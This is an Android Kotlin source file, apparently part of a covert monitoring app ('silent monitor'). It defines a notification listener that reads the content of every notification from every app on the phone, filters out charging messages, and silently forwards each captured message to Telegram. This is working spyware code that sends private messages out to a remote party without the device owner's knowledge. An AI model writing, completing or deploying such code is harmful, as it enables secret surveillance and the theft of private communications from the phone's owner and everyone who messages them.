package com.silent.monitor

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification

/**
 * Espelha TODAS as notificações do celular em tempo real,
 * filtrando o spam de carga/bateria do sistema (chega a 1 por minuto).
 */
class NotificationMirror : NotificationListenerService() {

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        try {
            val pkg = sbn.packageName ?: return
            if (pkg == packageName) return // ignora a si mesmo
            if (!TelegramSender.configured(this)) return

            val extras = sbn.notification?.extras ?: return
            val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
            val bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString()?.takeIf { it.isNotBlank() }
                ?: extras.getCharSequence(Notification.EXTRA_TEXT)?.toString().orEmpty()

            if (bigText.isBlank()) return

            // Filtro anti-spam: notificações de carga/bateria do sistema
            val tudo = (title + " " + bigText).lowercase()
            if (pkg == "com.android.systemui" &&
                (tudo.contains("carregando") || tudo.contains("carga total") || tudo.contains("conectar carregador"))) return

            // Dedup: se a mesma mensagem já foi capturada pela tela, não duplica
            val corpo = "$title: $bigText"
            if (!Dedup.isNew("$pkg|$bigText")) return
            TelegramSender.sendText(this, "📥 RECEBEU [$pkg]: $corpo")
        } catch (_: Exception) { }
    }
}
